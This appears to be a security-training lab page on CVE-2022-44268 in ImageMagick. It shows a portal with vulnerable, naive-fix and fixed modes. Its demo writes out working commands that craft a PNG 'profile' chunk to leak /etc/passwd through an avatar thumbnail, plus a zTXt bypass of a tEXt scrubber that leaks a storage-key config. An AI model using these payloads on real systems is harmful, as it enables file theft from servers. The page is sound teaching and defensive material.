---
id: imagemagick-file-read
category: A06
vulnerability: Outdated image library
title: An old ImageMagick puts the files it reads into a profile picture
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 40
needs: converter
cwe: CWE-200
severity: 4
severity_reason: Any customer reads files from the image service, its storage key included
guide-1-why: Find the version first. The portal's licence notices name the ImageMagick its image service runs, `7.1.0-49`, and `vulncheck.py` matches it against an advisory snapshot: CVE-2022-44268, a file read through a PNG.
guide-2-why: A real 8×8 PNG with one text chunk more: keyword `profile`, value `/etc/passwd`. Any image editor would show a grey square; `png-profile.py` writes it with the standard library only.
guide-3-why: Anna is an ordinary customer. The attacker box signs in as her and keeps her session in `~/vulnerable.jar`, so curl can upload as her.
guide-4-why: The upload is the same request the Account page's own uploader sends: the PNG as the body, `image/png`. The portal hands it to the image service, which makes a 96×96 thumbnail with ImageMagick and sends it back to be stored.
guide-5-why: Anna downloads her own new profile picture. ImageMagick 7.1.0-49 read the file the `profile` chunk names and wrote it into the thumbnail as a hex profile, and `png-profile.py read` decodes it: the image service's `/etc/passwd`.
guide-6-why: After the 2023 write-up the team added a scrubber in front of the same ImageMagick. The scan still says 7.1.0-49, inside CVE-2022-44268.
guide-7-why: The write-up's own proof of concept, a tEXt chunk, for this mode's file.
guide-8-why: Sign in again in this mode: each mode has its own sessions.
guide-9-why: The same upload. The scrubber drops every tEXt chunk before ImageMagick sees the image, so the profile picture is an ordinary grey square.
guide-10-why: The thumbnail holds no profile. The scrubber stopped the payload everyone had seen.
guide-11-why: PNG has three text chunks: tEXt, zTXt (compressed) and iTXt (international). The same keyword in a zTXt chunk, and a file worth more than `/etc/passwd`: the image service's own configuration.
guide-12-why: The upload. The scrubber knows only tEXt, and libpng hands ImageMagick every text chunk alike.
guide-13-why: The thumbnail carries `media-store.ini`: the endpoint, bucket and key of the store the avatars are published to.
guide-14-why: Fixed upgraded the image service to ImageMagick 7.1.2-25 and has no scrubber. Sign in once more.
guide-15-why: The zTXt image that got past the scrubber.
guide-16-why: The upload works as before: the profile picture is updated.
guide-17-why: No profile in the thumbnail. 7.1.2-25 treats a `profile` chunk as plain text and reads no file, whatever chunk carries it.
summary-vulnerability: The image service runs ImageMagick 7.1.0-49, which reads the file a PNG `profile` text chunk names and embeds it in the thumbnail.
summary-exploit: Anna uploads a PNG whose `profile` chunk says `/etc/passwd`, and the thumbnail she downloads holds the file.
summary-fix: Fixed runs ImageMagick 7.1.2-25, outside the advisory; a scrubber in front of the old version was not enough.
guide-5-highlight: root:x:0:0:root:/root:/bin/bash
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html
source: converter/src/variants/imagemagick-file-read
---

## What

Account → Profile picture in the customer portal: a customer uploads a PNG, and the portal shows it at 96×96. The
portal doesn't resize images itself. It sends each upload to Nordvik's **image service**, which runs **ImageMagick**,
the image library behind countless upload forms, CMS plug-ins and thumbnailers, and stores the thumbnail that comes
back.

Neither the portal's code nor the image service's is wrong. The flaw is in the ImageMagick the service ships: an old
version takes a PNG text chunk named `profile` as **the name of a file to read**, and writes that file's contents into
the image it produces. That is **information exposure** through a **vulnerable and outdated component**. The attacker
uploads an image and downloads the result, the same as any customer, and the result holds files from a server they
can't reach.

Here every step is in the attacker's terminal: the upload is a file the attacker made, and the thumbnail is read
byte by byte. The Victim pane is Anna's own browser, where her Account page shows the same picture.

## Demo

**1. Vulnerable.** The attacker first finds the version. Builds publish the libraries they ship and their licences
in a notices file; `vulncheck.py` reads it and matches it against an advisory snapshot:

```attacker-terminal
/opt/tools/vulncheck.py http://10.68.0.12:3000/v/imagemagick-file-read/vulnerable/third-party-notices.txt
```

`imagemagick 7.1.0-49  (page)`, and under it `CVE-2022-44268 … fixed in 7.1.0-52`: a PNG text chunk named profile
makes the converter embed a local file in its output. The image: an 8×8 grey PNG with one text chunk more, keyword
`profile`, value a path:

```attacker-terminal
/opt/tools/png-profile.py make ~/avatar-vulnerable.png /etc/passwd
```

Anna signs in from the attacker box, which keeps her session cookie in `~/vulnerable.jar`:

```attacker-terminal
/opt/tools/portal-login.py imagemagick-file-read/vulnerable anna.berg midsommar-pole-7
```

The upload is the request the Account page's uploader sends, the PNG as the body:

```attacker-terminal
curl -s -b ~/vulnerable.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-vulnerable.png http://portal:3000/v/imagemagick-file-read/vulnerable/api/avatar
```

`Profile picture updated.` The portal passed the image to the image service, which resized it with ImageMagick and
sent the thumbnail back; the presenter's trace shows the portal storing it. Now Anna downloads her own profile
picture and reads its text chunks:

```attacker-terminal
curl -s -b ~/vulnerable.jar -o ~/thumb-vulnerable.png http://portal:3000/v/imagemagick-file-read/vulnerable/account/avatar.png && /opt/tools/png-profile.py read ~/thumb-vulnerable.png
```

`root:x:0:0:root:/root:/bin/bash`, `daemon:x:1:1:…`, down to `node:x:1000:1000`: the image service's
`/etc/passwd`. ImageMagick read the file the chunk named and wrote it into the thumbnail as a `Raw profile type`
chunk, hex-encoded. In a browser the picture is still a grey square.

**2. Naive fix.** After the 2023 write-up, whose proof of concept is a tEXt chunk, the team strips tEXt chunks before
converting. Switch to *Naive fix* (press `2`) and scan it:

```attacker-terminal
/opt/tools/vulncheck.py http://10.68.0.12:3000/v/imagemagick-file-read/naive/third-party-notices.txt
```

`imagemagick 7.1.0-49` again: the same library, still inside CVE-2022-44268. The write-up's tEXt image:

```attacker-terminal
/opt/tools/png-profile.py make ~/avatar-naive.png /etc/passwd
```

Sign in in this mode (each mode has its own sessions):

```attacker-terminal
/opt/tools/portal-login.py imagemagick-file-read/naive anna.berg midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/naive.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-naive.png http://portal:3000/v/imagemagick-file-read/naive/api/avatar
```

`Profile picture updated.`, and the thumbnail:

```attacker-terminal
curl -s -b ~/naive.jar -o ~/thumb-naive.png http://portal:3000/v/imagemagick-file-read/naive/account/avatar.png && /opt/tools/png-profile.py read ~/thumb-naive.png
```

`no profile in this image`. The scrubber dropped the chunk. But PNG has three kinds of text chunk: tEXt, zTXt
(compressed) and iTXt (international text). The same keyword in a zTXt chunk, and a better file, the image service's
own configuration:

```attacker-terminal
/opt/tools/png-profile.py make ~/avatar-naive.png /srv/converter/media-store.ini --chunk zTXt
```

```attacker-terminal
curl -s -b ~/naive.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-naive.png http://portal:3000/v/imagemagick-file-read/naive/api/avatar
```

```attacker-terminal
curl -s -b ~/naive.jar -o ~/thumb-naive.png http://portal:3000/v/imagemagick-file-read/naive/account/avatar.png && /opt/tools/png-profile.py read ~/thumb-naive.png
```

`endpoint = https://media.nordvik.internal`, `bucket = nordvik-avatars`, and `secret_key =
DEMO-MEDIA-STORE-KEY-NOT-REAL`: the key of the store the avatars are published to. The scrubber filtered the
payload, not the flaw.

**3. Fixed.** Switch to *Fixed* (press `3`). The image service runs ImageMagick 7.1.2-25 and has no scrubber. Sign in:

```attacker-terminal
/opt/tools/portal-login.py imagemagick-file-read/fixed anna.berg midsommar-pole-7
```

The zTXt image that got past the scrubber:

```attacker-terminal
/opt/tools/png-profile.py make ~/avatar-fixed.png /srv/converter/media-store.ini --chunk zTXt
```

```attacker-terminal
curl -s -b ~/fixed.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-fixed.png http://portal:3000/v/imagemagick-file-read/fixed/api/avatar
```

`Profile picture updated.`: the feature works as before.

```attacker-terminal
curl -s -b ~/fixed.jar -o ~/thumb-fixed.png http://portal:3000/v/imagemagick-file-read/fixed/account/avatar.png && /opt/tools/png-profile.py read ~/thumb-fixed.png
```

`no profile in this image`. The thumbnail is a 96×96 PNG with the `profile` text copied as text, and no file in it.

## Why

The image service's code is the same in every mode (`convert.ts`): it writes the upload to a fresh folder and runs
`magick in.png -resize 96x96 out.png` with no shell. Each mode file names the ImageMagick it runs
(`vulnerable.ts`):

```ts
magick: "/opt/imagemagick-7.1.0-49/bin/magick",
```

- **A PNG may carry text chunks**: a keyword and a value, such as `Author` or `Comment`. ImageMagick reads them into
  the image's properties, and it gives one keyword a meaning of its own: `profile`, which it took as the **name of a
  file holding a profile** (colour or metadata) to attach to the image.
- **Version 7.1.0-49 read that file** from the server's disk and attached its bytes to the image. Writing the
  thumbnail, it saved every attached profile in a `Raw profile type` text chunk, hex-encoded, so the file left
  inside the output (CVE-2022-44268, fixed in 7.1.0-52). Whatever the image service's user can read is one upload
  away: `/etc/passwd`, the service's configuration, its environment in `/proc/self/environ`.
- **The output goes back to the person who sent the input.** Thumbnailers, preview generators and document
  converters all do this by design, so a file read inside the library becomes a download. Nobody at Nordvik wrote
  the line that reads the file, and nothing in the portal's code could have stopped it.

The naive fix, `naive.ts`, keeps 7.1.0-49 and drops one kind of chunk before the conversion:

```ts
scrub: ["tEXt"],
```

- **It blocks the proof of concept, not the bug.** ImageMagick asks libpng for the image's text, and libpng returns
  tEXt, zTXt and iTXt chunks in one list: a `profile` keyword in a compressed zTXt chunk reaches the same code.
- **A filter in front of a vulnerable parser has to parse like it**, every chunk type, every encoding, every
  keyword spelling. Each mismatch is a bypass, and the upstream fix is a version number away.

## Fix

Fixed runs the current ImageMagick 7.1.x, outside the advisory, with no scrubber (`fixed.ts`):

```ts
magick: "/opt/imagemagick-7.1.2-25/bin/magick",
```

- **Upgrade to the advisory's "fixed in" version or later.** From 7.1.0-52 a `profile` text chunk is only text; no
  file is read. A version scan (vulncheck here, Trivy or grype on the real image) shows "still in range" for a
  scrubber in front of the same version.
- **Know what each service runs**, including libraries built into an image from source: list them (an SBOM, or the
  notices file you already publish), and rebuild when an advisory names one.
- **Keep the converter's reach small.** It should run as a user that can read nothing but the job, in a container
  with no secrets in its files or environment, with a policy that allows only the formats you accept
  (`policy.xml`, as this image service has), so the next file-read bug finds nothing worth taking.
- **Strip metadata you don't need** from images you publish, after the conversion, with a maintained library: it
  removes what an old one put there, and what customers never meant to share (GPS positions in a photo).

The diff below is the real change between the vulnerable and the fixed mode file: the ImageMagick the mode runs.

## Recap

- A library's bug is your bug: here an image library read files from the server and returned them inside a profile
  picture.
- ImageMagick before 7.1.0-52 took a PNG text chunk named `profile` as a file to read, and embedded the file in the
  image it wrote.
- Filtering the proof of concept's tEXt chunk left zTXt; only the upgrade closed the flaw.
- Upgrade past every advisory, inventory what each service ships, and run converters with nothing to read.
- Weakness: [CWE-200: Exposure of Sensitive Information to an Unauthorized Actor](https://cwe.mitre.org/data/definitions/200.html),
  in a component that is [CWE-1104: Use of Unmaintained Third Party Components](https://cwe.mitre.org/data/definitions/1104.html).
- Further reading: the [OWASP Vulnerable Dependency Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html)
  and the [File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html).
